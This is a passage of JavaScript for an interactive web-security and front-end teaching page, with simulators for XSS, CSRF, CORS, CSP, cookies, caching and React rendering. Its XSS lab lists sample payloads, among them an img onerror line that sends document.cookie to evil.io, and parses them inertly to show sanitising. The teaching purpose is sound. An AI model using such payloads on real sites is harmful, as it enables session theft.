  ['outer','middle'].forEach(n=>{nodes[n].addEventListener('click',e=>add(n,'capture',e),true);nodes[n].addEventListener('click',e=>add(n,'bubble',e));});
  nodes.inner.addEventListener('click',e=>add('inner','target',e));
  const play=()=>{log.innerHTML='';const items=q.slice();let i=0;
    const nx=()=>{Object.values(nodes).forEach(x=>{x.style.background='';x.style.outline=''});if(i>=items.length)return;const [n,p]=items[i++];
      if(p==='stopped'){log.insertAdjacentHTML('beforeend',`<div><b style="color:var(--bad)">stopped</b><span>stopPropagation() at div.middle. Nothing further hears the event.</span></div>`);return;}
      const nd=nodes[n];if(n==='inner')nd.style.outline='3px solid var(--c4)';else nd.style.background='color-mix(in srgb,var(--c4) 25%,transparent)';
      log.insertAdjacentHTML('beforeend',`<div><b style="color:${p==='capture'?'var(--c1)':p==='target'?'var(--c4)':'var(--c2)'}">${p}</b><span class="mono">${n==='inner'?'button.inner':'div.'+n} · currentTarget</span></div>`);setTimeout(nx,550);};nx();};
};
VIZ.xss=el=>{
  const b=hd(el,'XSS lab: what each rendering method does with a payload','Nothing here executes. The payload is parsed in an inert document so you can see what innerHTML would have created.');
  const P=['<img src=x onerror="fetch(\'//evil.io?c=\'+document.cookie)">','<b>Hello</b> <script>steal()<\/script>','<a href="javascript:alert(1)">Profile</a>','Just a normal comment'];
  b.innerHTML=`<label><span class="lbl">User input (try your own)</span><input type="text" id="xs-in"></label><div class="ctrls" style="margin-top:10px"><span class="lbl">Payloads</span>${P.map((p,i)=>`<button class="btn" data-i="${i}">${['img onerror','script tag','javascript: URL','harmless'][i]}</button>`).join('')}</div><div id="xs-out" style="display:grid;grid-template-columns:repeat(auto-fit,minmax(230px,1fr));gap:12px"></div>`;
  const inp=b.querySelector('#xs-in');inp.value=P[0];
  const run=()=>{const v=inp.value;const doc=new DOMParser().parseFromString('<body>'+v+'</body>','text/html');
    const bad=[];doc.body.querySelectorAll('*').forEach(n=>{if(n.tagName==='SCRIPT')bad.push('<script> element (runs only via some sinks, but never trust it)');[...n.attributes].forEach(a=>{if(/^on/i.test(a.name))bad.push(a.name+' handler on <'+n.tagName.toLowerCase()+'>: runs automatically');if(/^(href|src|action|formaction)$/i.test(a.name)&&/^\s*javascript:/i.test(a.value))bad.push(a.name+'="javascript:…" runs on click');});});
    const clean=doc.body.cloneNode(true);clean.querySelectorAll('script,iframe,object,embed').forEach(n=>n.remove());clean.querySelectorAll('*').forEach(n=>[...n.attributes].forEach(a=>{if(/^on/i.test(a.name)||(/^(href|src|action)$/i.test(a.name)&&/^\s*javascript:/i.test(a.value)))n.removeAttribute(a.name);}));
    const box=(t,badge,cls,body)=>`<div style="border:1px solid var(--line);border-radius:12px;padding:12px"><p style="margin:0 0 8px;display:flex;justify-content:space-between;gap:8px;flex-wrap:wrap"><b style="font-size:14.5px">${t}</b><span class="badge ${cls}">${badge}</span></p>${body}</div>`;
    b.querySelector('#xs-out').innerHTML=box('el.innerHTML = input',bad.length?'XSS':'safe here',bad.length?'bad':'ok',bad.length?`<ul style="margin:0;padding-left:1.1em;font-size:13.5px">${bad.map(x=>`<li>${esc(x)}</li>`).join('')}</ul>`:'<p style="margin:0;font-size:13.5px;color:var(--mute)">No active content found, but this sink is still the wrong habit.</p>')+
      box('{input} in JSX / textContent','safe','ok',`<p style="margin:0 0 6px;font-size:13.5px;color:var(--mute)">Rendered as literal text:</p><div class="mono" style="font-size:12.5px;background:var(--soft);padding:8px;border-radius:8px;overflow-wrap:anywhere">${esc(v)}</div>`)+
      box('DOMPurify.sanitize(input)','sanitised','acc',`<p style="margin:0 0 6px;font-size:13.5px;color:var(--mute)">Markup kept, active parts removed:</p><div class="mono" style="font-size:12.5px;background:var(--soft);padding:8px;border-radius:8px;overflow-wrap:anywhere">${esc(clean.innerHTML)||'(empty)'}</div>`);};
  inp.oninput=run;b.onclick=e=>{const t=e.target.closest('[data-i]');if(t){inp.value=P[+t.dataset.i];run();}};run();
};

VIZ.csrf=el=>{
  const b=hd(el,'CSRF: does the bank cookie go along?','evil.com tries to make your browser call bank.com. Choose the cookie’s SameSite value and the attack technique.');
  let ss='None',tech='form',tok=false;
  const T={form:'Hidden form, auto-POST to /transfer',link:'Link click, top-level GET',img:'<img src="bank.com/transfer?to=evil">',fetch:'fetch() with credentials'};
  segs(b,'SameSite',[['None','None; Secure'],['Lax','Lax (default)'],['Strict','Strict']],ss,v=>{ss=v;draw()});
  segs(b,'Technique',Object.entries(T).map(([k,v])=>[k,v.split(',')[0].split(' to ')[0]]),tech,v=>{tech=v;draw()});
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox" id="cs-tok"> Server requires a CSRF token</label>';b.appendChild(c);
  const st=document.createElement('div');b.appendChild(st);
  c.querySelector('input').onchange=e=>{tok=e.target.checked;draw()};
  const draw=()=>{const sent=ss==='None'||(ss==='Lax'&&tech==='link');const changes=tech!=='link';
    const win=sent&&!tok&&(tech!=='fetch'||true);
    let res,cls;
    if(!sent){res='Cookie not sent: the bank sees an anonymous request. Attack fails.';cls='ok';}
    else if(tok&&tech!=='link'){res='The cookie is sent, but the request lacks the secret token evil.com can’t read. Rejected.';cls='ok';}
    else if(tech==='link'){res='The cookie is sent on top-level GET navigation. Safe only if GET never changes state. A GET that transfers money is the bug.';cls='acc';}
    else if(tech==='fetch'){res='The cookie is sent and the request is processed, so the transfer happens. CORS only stops evil.com from reading the response, not from causing the side effect.';cls='bad';}
    else{res='The cookie is sent and the bank processes the transfer. Attack succeeds.';cls='bad';}
    st.innerHTML=`<div class="box3" style="margin-top:6px"><div class="who"><h4>evil.com</h4><p class="mono" style="font-size:12.5px">${esc(T[tech])}</p></div><div class="who" style="border-color:${sent?'var(--bad)':'var(--ok)'}"><h4>Your browser</h4><p>Cookie jar: <span class="mono">session=abc123; SameSite=${ss}</span></p><p style="margin-top:6px"><span class="badge ${sent?'bad':'ok'}">${sent?'cookie attached':'cookie withheld'}</span></p></div><div class="who"><h4>bank.com</h4><p>POST /transfer · ${changes?'state-changing':'GET navigation'}</p></div></div><div class="step-note" style="border-left-color:var(--${cls==='ok'?'ok':cls==='bad'?'bad':'acc2'})">${esc(res)}</div>`;void win;};
  draw();
};

VIZ.cors=el=>{
  const b=hd(el,'CORS simulator: will the browser let your JS read it?','Your page is https://app.com, calling https://api.com.');
  const s={m:'GET',ct:'none',h:'none',cred:false,acao:'exact',acac:false,meth:true};
  const box=document.createElement('div');
  const draw=()=>{const simpleCT=['none','text/plain','form-urlencoded'].includes(s.ct);const simple=['GET','HEAD','POST'].includes(s.m)&&simpleCT&&s.h==='none';
    const acaoOk=s.acao==='exact'||(s.acao==='*'&&!s.cred);const credOk=!s.cred||s.acac;
    const rows=[];let ok=true,reason='';
    if(!simple){rows.push(['→ OPTIONS','Preflight: Access-Control-Request-Method: '+s.m+(s.h!=='none'?', Request-Headers: '+s.h.toLowerCase():'')+(s.ct!=='none'&&!simpleCT?', content-type':'')]);
      const pfOk=acaoOk&&credOk&&s.meth;rows.push(['← 204',pfOk?'Allow-Origin: '+(s.acao==='exact'?'https://app.com':'*')+', Allow-Methods: '+s.m+(s.h!=='none'||!simpleCT?', Allow-Headers ok':''):'Preflight response fails the check']);
      if(!pfOk){ok=false;reason=!s.meth?'Allow-Methods doesn’t include '+s.m+'. The real request is never sent.':!acaoOk?(s.acao==='none'?'No Access-Control-Allow-Origin header.':'* isn’t allowed with credentials.'):'Credentials need Access-Control-Allow-Credentials: true.';}}
    if(ok){rows.push(['→ '+s.m,'Actual request'+(s.cred?' with cookies':'')+'. The server runs the handler.']);rows.push(['← 200',s.acao==='none'?'No CORS headers':'Allow-Origin: '+(s.acao==='exact'?'https://app.com':'*')+(s.acac?', Allow-Credentials: true':'')]);
      if(!acaoOk){ok=false;reason=s.acao==='none'?'The response has no Access-Control-Allow-Origin. The server did the work, but JS can’t read the result.':'Allow-Origin * isn’t valid for credentialed requests.';}
      else if(!credOk){ok=false;reason='A credentialed request without Allow-Credentials: true is blocked.';}}
    box.innerHTML=`<div class="metric"><div><span>Request type</span><b style="font-size:17px">${simple?'Simple':'Preflighted'}</b></div><div><span>JS can read response</span><b style="font-size:17px;color:${ok?'var(--ok)':'var(--bad)'}">${ok?'Yes':'Blocked'}</b></div></div><div class="seq">${rows.map(r=>`<div><b>${esc(r[0])}</b><span>${esc(r[1])}</span></div>`).join('')}</div><div class="step-note">${ok?'Passes. '+(simple?'Simple requests skip the preflight.':'The preflight approved it, then the real request ran.'):esc(reason)}</div>`;};
  const g=document.createElement('div');g.style.cssText='display:grid;grid-template-columns:repeat(auto-fit,minmax(280px,1fr));gap:0 20px';
  const L=document.createElement('div'),R=document.createElement('div');L.innerHTML='<p class="viz-t" style="font-size:14px">Request (app.com)</p>';R.innerHTML='<p class="viz-t" style="font-size:14px">Server config (api.com)</p>';
  segs(L,'Method',['GET','POST','PUT','DELETE'],s.m,v=>{s.m=v;draw()});
  segs(L,'Content-Type',[['none','none'],['form-urlencoded','form'],['text/plain','text'],['json','json']],s.ct,v=>{s.ct=v;draw()});
  segs(L,'Header',[['none','none'],['Authorization','Authorization'],['X-Custom','X-Custom']],s.h,v=>{s.h=v;draw()});
  segs(L,'credentials',[['0','omit'],['1','include']],'0',v=>{s.cred=v==='1';draw()});
  segs(R,'Allow-Origin',[['exact','https://app.com'],['*','*'],['none','missing']],s.acao,v=>{s.acao=v;draw()});
  segs(R,'Allow-Credentials',[['0','absent'],['1','true']],'0',v=>{s.acac=v==='1';draw()});
  segs(R,'Allow-Methods has it',[['1','yes'],['0','no']],'1',v=>{s.meth=v==='1';draw()});
  g.appendChild(L);g.appendChild(R);b.appendChild(g);b.appendChild(box);draw();
};

VIZ.csp=el=>{
  const b=hd(el,'CSP builder: what gets blocked?','Choose a policy and see how five real situations play out.');
  let mode='none',fa=false,obj=false;
  segs(b,'script-src',[['none','no CSP'],['self',"'self'"],['inline',"'self' 'unsafe-inline'"],['strict',"'nonce-r4nd' 'strict-dynamic'"]],mode,v=>{mode=v;draw()});
  const c=document.createElement('div');c.className='ctrls';c.innerHTML="<label class='toggle'><input type='checkbox' data-k='fa'> frame-ancestors 'none'</label><label class='toggle'><input type='checkbox' data-k='obj'> object-src 'none'</label>";b.appendChild(c);
  c.onchange=e=>{if(e.target.dataset.k==='fa')fa=e.target.checked;else obj=e.target.checked;draw();};
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{const hdr=mode==='none'&&!fa&&!obj?'(no Content-Security-Policy header)':'Content-Security-Policy: '+[mode==='self'?"script-src 'self'":mode==='inline'?"script-src 'self' 'unsafe-inline'":mode==='strict'?"script-src 'nonce-r4nd' 'strict-dynamic'":'',obj?"object-src 'none'":'',fa?"frame-ancestors 'none'":''].filter(Boolean).join('; ');
    const R=[
      ['Injected <script>steal()<\/script> from XSS',mode==='none'||mode==='inline',0],
      ['Your own inline <script nonce="r4nd">',mode!=='self',1],
      ['Injected <script src="https://cdn.evil.io/x.js">',mode==='none',0],
      ['Inline onclick="…" handler',mode==='none'||mode==='inline',0],
      ['evil.com puts your page in an <iframe>',!fa,0],
      ['<object data="plugin.swf">',!obj,0]];
    out.innerHTML=`<pre style="white-space:pre-wrap"><code>${esc(hdr)}</code></pre><div class="tbl"><table><thead><tr><th>Situation</th><th>Result</th></tr></thead><tbody>${R.map(r=>`<tr><td>${esc(r[0])}</td><td><span class="badge ${r[1]===!!r[2]?'ok':'bad'}">${r[1]?'allowed':'blocked'}${r[2]&&!r[1]?' (breaks your app)':''}</span></td></tr>`).join('')}</tbody></table></div><div class="step-note">${mode==='inline'?"'unsafe-inline' defeats most of the point: injected inline scripts run again.":mode==='self'?"'self' blocks inline scripts, including your own, unless you move them to files. Host allowlists are also easy to bypass via JSONP or open redirects on allowed hosts.":mode==='strict'?'Strict CSP: only scripts carrying this response’s random nonce run, and scripts they load inherit trust through strict-dynamic. Injected markup has no nonce, so it’s blocked.':'Without a CSP the browser runs everything. Your only defence is never injecting.'}</div>`;};
  draw();
};

VIZ.storechooser=el=>{
  const b=hd(el,'Storage chooser','Answer four questions about the data.');
  const s={srv:'no',sens:'no',size:'small',life:'yes'};
  segs(b,'Must the server see it on every request?',[['yes','Yes'],['no','No']],s.srv,v=>{s.srv=v;draw()});
  segs(b,'Is it sensitive (a token or secret)?',[['yes','Yes'],['no','No']],s.sens,v=>{s.sens=v;draw()});
  segs(b,'How much data?',[['small','Under 4 KB'],['mid','Up to a few MB'],['large','Large, structured or files']],s.size,v=>{s.size=v;draw()});
  segs(b,'Must it survive closing the tab?',[['yes','Yes'],['no','No, this tab only']],s.life,v=>{s.life=v;draw()});
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{let r,why,code;
    if(s.srv==='yes'){r='Cookie';why=s.sens==='yes'?'Set it from the server with HttpOnly; Secure; SameSite=Lax so JavaScript can’t read it.':'The only storage the browser sends automatically. Keep it small; it rides on every request.';code=`Set-Cookie: ${s.sens==='yes'?'__Host-session=…; HttpOnly; Secure; SameSite=Lax; Path=/':'locale=en-IN; Max-Age=31536000; Secure; SameSite=Lax'}`;}
    else if(s.sens==='yes'){r='Memory, or an httpOnly cookie';why='Any JS-readable storage is readable by XSS. Keep short-lived tokens in a variable and refresh through an httpOnly cookie.';code='let accessToken = null; // refreshed via httpOnly cookie on load';}
    else if(s.size==='large'){r='IndexedDB';why='Asynchronous, structured, indexed and quota-sized. For cached HTTP responses use the Cache API instead.';code="const db = await openDB('app', 1, { upgrade(db) { db.createObjectStore('notes', { keyPath: 'id' }); } });";}
    else if(s.life==='no'){r='sessionStorage';why='Scoped to this tab and cleared when it closes. Good for a multi-step form draft or a scroll position.';code="sessionStorage.setItem('checkout-step', '2');";}
    else{r='localStorage';why='Persistent, origin-wide and simple. Remember it’s synchronous and string-only: wrap it in try/catch and JSON.';code="localStorage.setItem('theme', JSON.stringify('dark'));";}
    out.innerHTML=`<div class="out" style="font-size:16px"><span class="lbl">Use</span><br><b style="font:800 24px Inter;color:var(--acc)">${r}</b><p style="margin:6px 0 0">${esc(why)}</p></div><pre><code>${esc(code)}</code></pre>`;};
  draw();
};

VIZ.cookie=el=>{
  const b=hd(el,'Cookie builder','Toggle attributes to build the Set-Cookie header and see who can read or receive the cookie.');
  const s={name:'session',http:true,sec:true,ss:'Lax',dom:'host',age:'session',part:false,host:false};
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox" data-k="http" checked> HttpOnly</label><label class="toggle"><input type="checkbox" data-k="sec" checked> Secure</label><label class="toggle"><input type="checkbox" data-k="part"> Partitioned</label><label class="toggle"><input type="checkbox" data-k="host"> __Host- prefix</label>';b.appendChild(c);
  c.onchange=e=>{s[e.target.dataset.k]=e.target.checked;draw();};
  segs(b,'SameSite',['Strict','Lax','None'],s.ss,v=>{s.ss=v;draw()});
  segs(b,'Domain',[['host','host-only (omit)'],['wide','Domain=example.com']],s.dom,v=>{s.dom=v;draw()});
  segs(b,'Lifetime',[['session','session'],['7d','Max-Age=604800'],['1y','Max-Age=31536000']],s.age,v=>{s.age=v;draw()});
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{const nm=(s.host?'__Host-':'')+s.name;const parts=[nm+'=abc123'];if(s.dom==='wide')parts.push('Domain=example.com');parts.push('Path=/');if(s.age!=='session')parts.push('Max-Age='+(s.age==='7d'?604800:31536000));if(s.sec)parts.push('Secure');if(s.http)parts.push('HttpOnly');parts.push('SameSite='+s.ss);if(s.part)parts.push('Partitioned');
    const errs=[];if(s.ss==='None'&&!s.sec)errs.push('SameSite=None without Secure: browsers reject this cookie.');if(s.host&&(!s.sec||s.dom==='wide'))errs.push('__Host- requires Secure, Path=/ and no Domain: rejected.');if(s.part&&!s.sec)errs.push('Partitioned requires Secure.');
    const ok=!errs.length;const Y=x=>`<span class="badge ${x?'ok':'bad'}">${x?'yes':'no'}</span>`;
    out.innerHTML=`<pre style="white-space:pre-wrap"><code>Set-Cookie: ${esc(parts.join('; '))}</code></pre>${errs.map(e=>`<div class="note" style="margin:8px 0"><b>Rejected.</b> ${esc(e)}</div>`).join('')}<div class="tbl"><table><tbody>
      <tr><td>document.cookie can read it (XSS can steal it)</td><td>${Y(ok&&!s.http)}</td></tr>
      <tr><td>Sent to api.example.com</td><td>${Y(ok&&s.dom==='wide')}</td></tr>
      <tr><td>Sent on a cross-site POST (CSRF vector)</td><td>${Y(ok&&s.ss==='None')}</td></tr>
      <tr><td>Sent when following a link from another site</td><td>${Y(ok&&s.ss!=='Strict')}</td></tr>
      <tr><td>Sent over plain http://</td><td>${Y(ok&&!s.sec)}</td></tr>
      <tr><td>Survives a browser restart</td><td>${Y(ok&&s.age!=='session')}</td></tr></tbody></table></div>`;};
  draw();
};

VIZ.layers=el=>{
  const b=hd(el,'Follow a request through the caches','Pick a scenario. The request travels right until a layer can answer it.');
  const L=[['Memory cache','in-page'],['Service worker','your code'],['HTTP disk cache','Cache-Control'],['CDN edge','shared, nearby'],['Origin server','app + DB']];
  const S={mem:[0,0,'Same image used twice on the page: answered from memory in about 0 ms.'],sw:[1,3,'The service worker’s fetch handler answers from the Cache API. It works offline too.'],fresh:[2,2,'Within max-age: served from disk with no network request. DevTools shows "(disk cache)".'],reval:[3,25,'Stale, so the browser revalidates with If-None-Match. The CDN replies 304 and the cached body is reused.'],cdn:[3,30,'Disk cache miss, CDN hit. One short round trip to a nearby edge.'],origin:[4,180,'Miss everywhere: full trip to the origin, which may itself query the database.']};
  const row=document.createElement('div');row.className='flow';const note=document.createElement('div');note.className='step-note';const met=document.createElement('div');met.className='metric';
  const draw=k=>{const [hit,ms,n]=S[k];row.innerHTML='<div class="chip"><b>Browser tab</b><small>fetch(/app.js)</small></div><span class="arw">→</span>'+L.map((l,i)=>`<div class="chip${i===hit?' ok':i<hit?' hot':' off'}"><b>${l[0]}</b><small>${i===hit?'answers here':i<hit?'miss, pass on':l[1]}</small></div>${i<L.length-1?'<span class="arw">→</span>':''}`).join('');met.innerHTML=`<div><span>Answered by</span><b style="font-size:16px">${L[hit][0]}</b></div><div><span>Typical latency</span><b>~${ms} ms</b></div>`;note.textContent=n;};
  segs(b,'Scenario',[['mem','Memory hit'],['sw','SW cache'],['fresh','Fresh HTTP cache'],['reval','Stale → 304'],['cdn','CDN hit'],['origin','Full miss']],'fresh',draw);
  b.appendChild(row);b.appendChild(met);b.appendChild(note);draw('fresh');
};

VIZ.httpcache=el=>{
  const b=hd(el,'HTTP cache simulator','The browser cached /api/products some time ago. Set the headers and the elapsed time, then see what happens on the next request.');
  const s={cc:'max-age=60',etag:true,changed:false,t:30};
  segs(b,'Cache-Control',[['max-age=60','max-age=60'],['no-cache','no-cache'],['no-store','no-store'],['swr','max-age=60, swr=120'],['immutable','max-age=1y, immutable']],s.cc,v=>{s.cc=v;draw()});
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox" data-k="etag" checked> Response had an ETag</label><label class="toggle"><input type="checkbox" data-k="changed"> Content changed on server</label>';b.appendChild(c);
  c.onchange=e=>{s[e.target.dataset.k]=e.target.checked;draw()};
  const sl=document.createElement('label');sl.className='lbl';sl.innerHTML='Time since cached: <b id="hc-t">30 s</b><input type="range" min="0" max="300" step="5" value="30">';b.appendChild(sl);
  sl.querySelector('input').oninput=e=>{s.t=+e.target.value;draw()};
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{b.querySelector('#hc-t').textContent=s.t+' s';const age=s.t;let steps=[],res,net,cls;
    const maxAge=s.cc==='immutable'?31536000:s.cc==='no-cache'||s.cc==='no-store'?0:60;
    if(s.cc==='no-store'){steps=['No copy was stored.','Full request to the server.'];res='200 OK, full download';net='Full body';cls='bad';}
    else if(age<maxAge){steps=[`Age ${age}s < max-age ${maxAge>60?'1 year':maxAge+'s'}: fresh.`,'No request sent at all.'];res='Served from disk cache';net='0 bytes';cls='ok';}
    else if(s.cc==='swr'&&age<maxAge+120){steps=[`Age ${age}s is past max-age 60s but inside the 120s stale-while-revalidate window.`,'The stale copy is returned instantly.','A background request revalidates and updates the cache for next time.'];res='Stale served instantly, refreshed in background';net='Background request';cls='acc';}
    else if(s.etag){steps=[s.cc==='no-cache'?'no-cache: must revalidate before every use.':`Age ${age}s ≥ max-age: stale.`,'Conditional request: If-None-Match: "v42"'].concat(s.changed?['The ETag no longer matches.']:['The ETag still matches.']);res=s.changed?'200 OK with the new body':'304 Not Modified, cached body reused';net=s.changed?'Full body':'Headers only';cls=s.changed?'bad':'ok';}
    else{steps=[s.cc==='no-cache'?'no-cache: must revalidate.':'Stale.','No validator to send, so a full request is needed.'];res='200 OK, full download';net='Full body';cls='bad';}
    out.innerHTML=`<div class="metric"><div><span>Outcome</span><b style="font-size:16px;white-space:normal">${res}</b></div><div><span>Network</span><b style="font-size:16px">${net}</b></div></div><div class="seq">${steps.map((x,i)=>`<div><b>step ${i+1}</b><span>${esc(x)}</span></div>`).join('')}</div>`;};
  draw();
};

VIZ.swstrat=el=>{
  const b=hd(el,'Service worker strategies','Choose a strategy, the network condition and whether the cache already has a copy.');
  const s={st:'swr',net:'online',cached:true};
  segs(b,'Strategy',[['cache','Cache first'],['network','Network first'],['swr','Stale-while-revalidate'],['netonly','Network only'],['cacheonly','Cache only']],s.st,v=>{s.st=v;draw()});
  segs(b,'Network',[['online','Fast'],['slow','Slow 3G'],['offline','Offline']],s.net,v=>{s.net=v;draw()});
  segs(b,'Cache',[['1','Has a copy'],['0','Empty']],'1',v=>{s.cached=v==='1';draw()});
  const out=document.createElement('div');b.appendChild(out);
  const NT={online:180,slow:2600,offline:null};
  const draw=()=>{const n=NT[s.net],c=s.cached;let shown,ms,upd,src,use;
    const net=()=>n==null?null:n;
    switch(s.st){case'cache':if(c){ms=8;src='cache';upd=false;}else if(n!=null){ms=n;src='network';upd=true;}else{ms=null;}use='Hashed static assets, fonts, the app shell.';break;
      case'network':if(n!=null){ms=n;src='network';upd=true;}else if(c){ms=8;src='cache (fallback)';upd=false;}else ms=null;use='HTML and API data where freshness matters but offline should still work.';break;
      case'swr':if(c){ms=8;src='cache';upd=n!=null;}else if(n!=null){ms=n;src='network';upd=true;}else ms=null;use='Avatars, feeds, non-critical API data: fast now, fresh next time.';break;
      case'netonly':ms=net();src='network';upd=false;use='Analytics beacons, payments, anything that must never be stale.';break;
      case'cacheonly':ms=c?8:null;src='cache';upd=false;use='Precached files during install, nothing else.';}
    const W=Math.max(ms||0,n||0,400);
    out.innerHTML=`<div class="lane"><span>Network</span><div class="track">${n!=null&&s.st!=='cacheonly'&&!(s.st==='cache'&&c)?`<div class="seg" style="left:0;width:${n/W*100}%;background:var(--c1);opacity:${src==='network'?1:.45}"></div>`:''}</div></div><div class="lane"><span>Cache</span><div class="track">${c&&s.st!=='netonly'?`<div class="seg" style="left:0;width:${Math.max(1.5,8/W*100)}%;background:var(--c2)"></div>`:''}</div></div><div class="metric"><div><span>User sees content after</span><b style="color:${ms==null?'var(--bad)':ms<50?'var(--ok)':'var(--ink)'}">${ms==null?'Error':ms+' ms'}</b></div><div><span>Served from</span><b style="font-size:16px">${ms==null?'nothing':src}</b></div><div><span>Cache updated</span><b style="font-size:16px">${upd?'yes':'no'}</b></div></div><div class="step-note"><b>Best for:</b> ${esc(use)}</div>`;};
  draw();
};

VIZ.rq=el=>{
  const b=hd(el,'TanStack Query: staleTime vs gcTime','A component mounts at 0 min and fetches. It unmounts at 1 min, and remounts later. Adjust the settings.');
  const s={stale:0,gc:5,re:3};
  const mk=(k,l,mn,mx,st,f)=>{const d=document.createElement('label');d.className='lbl';d.innerHTML=`${l}: <b>${f(s[k])}</b><input type="range" min="${mn}" max="${mx}" step="${st}" value="${s[k]}">`;d.querySelector('input').oninput=e=>{s[k]=+e.target.value;d.querySelector('b').textContent=f(s[k]);draw()};return d;};
  const g=document.createElement('div');g.style.cssText='display:grid;grid-template-columns:repeat(auto-fit,minmax(180px,1fr));gap:4px 18px';
  const fm=v=>v===0?'0 (default)':v+' min';
  g.appendChild(mk('stale','staleTime',0,10,.5,fm));g.appendChild(mk('gc','gcTime',0,10,.5,v=>v+' min'+(v===5?' (default)':'')));g.appendChild(mk('re','Remount at',1.5,12,.5,v=>v+' min'));
  b.appendChild(g);const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{const T=12,p=v=>Math.min(100,v/T*100);const gcEnd=1+s.gc;const gone=s.re>gcEnd;const stale=s.re>=s.stale;
    let res,cls;if(gone){res='The cache entry was garbage-collected at '+gcEnd+' min. Remount shows a loading state and does a fresh fetch.';cls='bad';}
    else if(stale){res='Cached data shows instantly, and because it’s stale a background refetch starts (isFetching true, isLoading false).';cls='acc';}
    else{res='Cached data shows instantly and is still fresh, so no request is made.';cls='ok';}
    out.innerHTML=`<div class="lane"><span>Fresh</span><div class="track"><div class="seg" style="left:0;width:${p(s.stale)}%;background:var(--c2)"></div></div></div><div class="lane"><span>In cache</span><div class="track"><div class="seg" style="left:0;width:${p(gcEnd)}%;background:var(--c1);opacity:.75"></div><div class="mark" style="left:${p(1)}%;border-color:var(--mute)"></div></div></div><div class="lane"><span>Remount</span><div class="track"><div class="mark" style="left:calc(${p(s.re)}% - 2px);border-left:4px solid var(--acc)"></div></div></div><div class="lane"><span></span><div style="flex:1;display:flex;justify-content:space-between;font-size:12.5px;color:var(--mute)" class="mono"><span>0</span><span>3</span><span>6</span><span>9</span><span>12 min</span></div></div><div class="step-note" style="border-left-color:var(--${cls==='ok'?'ok':cls==='bad'?'bad':'acc2'})">${esc(res)}</div>`;};
  draw();
};

VIZ.phases=el=>{
  const b=hd(el,'One click, five phases','A Counter shows "Clicked 0 times". The user clicks. Step through what React does.');
  const ST=['Trigger','Render','Reconcile','Commit','Effects'];
  const S=[[0,0,'setCount(1) is called in the click handler. React queues the update and batches it with any others from the same event.',['onClick → setCount(1)','update queued on Counter fiber']],
    [1,0,'React calls Counter() again with count = 1 and gets new elements back. This phase is pure and can be interrupted in concurrent mode. No DOM has been touched yet.',['Counter() → <button>Clicked 1 times</button>','children compared next']],
    [2,0,'The new elements are diffed against the current fiber tree. Same type (button), so the node is kept; only one text child differs.',['button: same type → keep DOM node','text "0" → "1": mark update']],
    [3,1,'React applies the minimal mutation synchronously, then runs useLayoutEffect callbacks. The browser hasn’t painted yet.',['DOM: textNode.nodeValue = "1"','useLayoutEffect(...) runs','browser paints']],
    [4,1,'After paint, React runs useEffect cleanups from the previous render, then the new effects. Perfect for subscriptions and logging, not for visual measurement.',['cleanup of previous useEffect','useEffect(...) runs']]];
  stepper(b,S.length,(i,st)=>{const s=S[i];st.innerHTML=`<div class="flow">${ST.map((x,j)=>`<div class="chip${j===i?' hot':j<i?'':' off'}" style="min-width:96px;text-align:center">${x}</div>${j<4?'<span class="arw">→</span>':''}`).join('')}</div><div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(220px,1fr));gap:14px;margin-top:14px"><div style="background:var(--soft);border-radius:12px;padding:16px;display:grid;place-items:center;min-height:120px"><span class="lbl">On screen</span><span style="border:1px solid var(--line);background:var(--panel);border-radius:9px;padding:10px 16px;font-weight:600">Clicked ${s[1]} times</span></div><div class="seq" style="margin:0">${s[3].map(x=>`<div><span class="mono" style="font-size:13px">${esc(x)}</span></div>`).join('')}</div></div><div class="step-note">${esc(s[2])}</div>`;});
};

VIZ.keys=el=>{
  const b=hd(el,'Keys decide where state goes','Each row has a real input whose text is kept as state, matched by key. Type in a box, then add an item at the top or reverse the list.');
  let mode='index';const base=[{id:'a1',name:'Mango'},{id:'b2',name:'Neem'},{id:'c3',name:'Tulsi'}];let items=base.slice();let state={};let nid=4;
  const reset=()=>{items=base.slice();state={};items.forEach((it,i)=>{state[mode==='index'?i:it.id]='note about '+it.name;});};
  segs(b,'key =',[['index','index'],['id','item.id']],mode,v=>{mode=v;reset();draw()});
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<button class="btn" data-a="add">Add item at top</button><button class="btn" data-a="rev">Reverse</button><button class="btn" data-a="del">Delete first</button><button class="btn" data-a="reset">Reset</button>';b.appendChild(c);
  const list=document.createElement('div');b.appendChild(list);const note=document.createElement('div');note.className='step-note';b.appendChild(note);
  const NAMES=['Peepal','Banyan','Ashoka','Jamun','Kadam'];
  const draw=()=>{let bad=0;list.innerHTML=items.map((it,i)=>{const k=mode==='index'?i:it.id;const v=state[k]||'';const mis=v&&!v.includes(it.name);if(mis)bad++;return `<div class="lane"><span class="mono" style="font-size:12.5px">key=${esc(String(k))}</span><div style="flex:1;display:flex;gap:10px;align-items:center;flex-wrap:wrap"><b style="width:80px">${esc(it.name)}</b><input type="text" data-k="${esc(String(k))}" value="${esc(v)}" style="flex:1;min-width:150px;${mis?'border-color:var(--bad)':''}" aria-label="Note for ${esc(it.name)}">${mis?'<span class="badge bad">wrong row</span>':''}</div></div>`}).join('');
    note.textContent=bad?`${bad} input${bad>1?'s show':' shows'} another item’s note. With index keys, state stays at a position while the items move underneath it.`:mode==='index'?'Looks fine until the order changes. Try adding an item at the top.':'Stable IDs: state moves with its item through any reorder, insert or delete.';};
  list.oninput=e=>{const k=e.target.dataset.k;if(k!=null)state[k]=e.target.value;};
  c.onclick=e=>{const a=e.target.closest('button');if(!a)return;const k=a.dataset.a;
    if(k==='add'){const n=NAMES[(nid-4)%NAMES.length];items=[{id:'n'+nid++,name:n}].concat(items);}
    else if(k==='rev')items=items.slice().reverse();else if(k==='del')items=items.slice(1);else reset();draw();};
  reset();draw();
};

VIZ.rerender=el=>{
  const b=hd(el,'Who re-renders?','Trigger a state update, then toggle React.memo and an inline prop. Flashing nodes re-rendered; the counter shows how many times.');
